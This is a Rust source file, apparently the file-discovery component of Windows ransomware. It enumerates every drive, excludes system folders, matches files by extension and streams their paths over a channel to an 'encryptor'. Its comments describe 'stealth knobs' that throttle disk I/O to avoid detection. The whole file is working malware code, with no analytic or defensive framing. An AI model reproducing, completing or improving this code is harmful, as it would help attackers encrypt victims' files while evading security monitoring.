use std::collections::VecDeque;
use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use std::sync::mpsc::{Receiver, SyncSender, sync_channel};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use sysinfo::Disks;
use windows::Win32::Storage::FileSystem::*;
use windows::core::PCWSTR;

// Stealth knobs. 1ms per directory keeps disk utilization below sustained-burst
// detection while leaving wall time tolerable (5000 dirs = 5s throttle tax).
const WALK_THROTTLE_MS: u64 = 1;

// Cap on concurrent volume walkers. 4 threads is enough to overlap the I/O on
// C:, D:, and any USB drives, without paying context-switch overhead on
// single-disk machines.
const MAX_WALKERS: usize = 4;

fn wide_to_string(buf: &[u16]) -> String {
    let len = buf.iter().position(|&c| c == 0).unwrap_or(buf.len());
    String::from_utf16_lossy(&buf[..len])
}

pub fn drive_roots() -> Vec<PathBuf> {
    Disks::new_with_refreshed_list()
        .list()
        .iter()
        .map(|d| d.mount_point().to_path_buf())
        .collect()
}

pub fn collect_roots() -> Vec<PathBuf> {
    drive_roots()
}

pub fn is_excluded_dir(p: &Path) -> bool {
    let excluded = [
        "windows",
        "program files",
        "program files (x86)",
        "programdata",
        "$recycle.bin",
        "system volume information",
        "recovery",
        "perflogs",
        "documents and settings",
    ];
    for component in p.components() {
        if let std::path::Component::Normal(name) = component {
            let name = name.to_string_lossy().to_lowercase();
            if excluded.contains(&name.as_str()) {
                return true;
            }
        }
    }
    false
}

fn is_directory(data: &WIN32_FIND_DATAW) -> bool {
    data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY.0 != 0
}

/// One directory open per call, filtering entries against every extension in
/// `ext`. Each `ext` entry must be a lowercase dotted suffix (`".txt"`).
pub fn extract_files_stealthy(ext: &[String], root: &Path) -> Vec<PathBuf> {
    let mut targets = Vec::new();
    let pattern = root.join("*");
    let wide_path: Vec<u16> = OsStr::new(&pattern)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    unsafe {
        let mut data = WIN32_FIND_DATAW::default();
        let handle = match FindFirstFileExW(
            PCWSTR(wide_path.as_ptr()),
            FindExInfoBasic,
            &mut data as *mut _ as *mut _,
            FindExSearchNameMatch,
            None,
            FIND_FIRST_EX_FLAGS(0),
        ) {
            Ok(h) => h,
            Err(_) => return targets,
        };

        loop {
            if !is_directory(&data) {
                let name = wide_to_string(&data.cFileName);
                if name != "." && name != ".." {
                    let lower = name.to_lowercase();
                    let matched = ext.iter().any(|pat| {
                        // "*.txt" -> ".txt", ".txt" -> ".txt", "txt" -> "txt"
                        let suffix = pat.strip_prefix('*').unwrap_or(pat);
                        lower.ends_with(suffix)
                    });
                    if matched {
                        targets.push(root.join(name));
                    }
                }
            }
            if FindNextFileW(handle, &mut data).is_err() {
                break;
            }
        }
        let _ = FindClose(handle);
    }

    targets
}
fn subdirs(parent: &Path) -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    let pattern = parent.join("*");
    let wide_path: Vec<u16> = OsStr::new(&pattern)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    unsafe {
        let mut data = WIN32_FIND_DATAW::default();
        let handle = match FindFirstFileExW(
            PCWSTR(wide_path.as_ptr()),
            FindExInfoBasic,
            &mut data as *mut _ as *mut _,
            FindExSearchNameMatch,
            None,
            FIND_FIRST_EX_FLAGS(0),
        ) {
            Ok(h) => h,
            Err(_) => return dirs,
        };

        loop {
            let name = wide_to_string(&data.cFileName);
            if name != "." && name != ".." && is_directory(&data) {
                dirs.push(parent.join(&name));
            }
            if FindNextFileW(handle, &mut data).is_err() {
                break;
            }
        }
        let _ = FindClose(handle);
    }

    dirs
}

/// Serial walk. Kept for callers that want one volume synchronously.
pub fn walk_volume(root: &Path, ext: Vec<String>) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let mut queue: VecDeque<PathBuf> = VecDeque::new();
    queue.push_back(root.to_path_buf());

    while let Some(dir) = queue.pop_front() {
        if is_excluded_dir(&dir) {
            continue;
        }

        found.extend(extract_files_stealthy(&ext, &dir));

        for sub in subdirs(&dir) {
            queue.push_back(sub);
        }
    }

    found
}

/// Parallel walk across all roots, streaming paths back on a bounded channel.
/// Files start arriving on the receiver before the walk finishes, so the
/// encryptor overlaps with the walker instead of waiting for a full discovery
/// pass. The bound gives the walker backpressure: when the encryptor is behind,
/// `send` blocks instead of ballooning memory.
pub fn walk_roots_parallel(
    roots: Vec<PathBuf>,
    ext: Vec<String>,
    capacity: usize,
) -> Receiver<PathBuf> {
    let (tx, rx) = sync_channel::<PathBuf>(capacity);

    let roots = Arc::new(Mutex::new(roots));
    let walker_count = MAX_WALKERS
        .min({
            let g = roots.lock().unwrap();
            g.len()
        })
        .max(1);

    for _ in 0..walker_count {
        let tx: SyncSender<PathBuf> = tx.clone();
        let ext = ext.clone();
        let roots = Arc::clone(&roots);
        thread::spawn(move || {
            loop {
                let root = {
                    let mut g = roots.lock().unwrap();
                    match g.pop() {
                        Some(p) => p,
                        None => break,
                    }
                };
                walk_streaming(&root, &ext, &tx);
            }
        });
    }

    // Original tx drops here. Receiver unblocks once every walker drops its
    // clone.
    rx
}

fn walk_streaming(root: &Path, ext: &[String], tx: &SyncSender<PathBuf>) {
    let mut queue: VecDeque<PathBuf> = VecDeque::new();
    queue.push_back(root.to_path_buf());

    while let Some(dir) = queue.pop_front() {
        if is_excluded_dir(&dir) {
            continue;
        }

        for file in extract_files_stealthy(ext, &dir) {
            if tx.send(file).is_err() {
                // Encryptor gone. Stop walking.
                return;
            }
        }

        for sub in subdirs(&dir) {
            queue.push_back(sub);
        }

        if WALK_THROTTLE_MS > 0 {
            thread::sleep(Duration::from_millis(WALK_THROTTLE_MS));
        }
    }
}
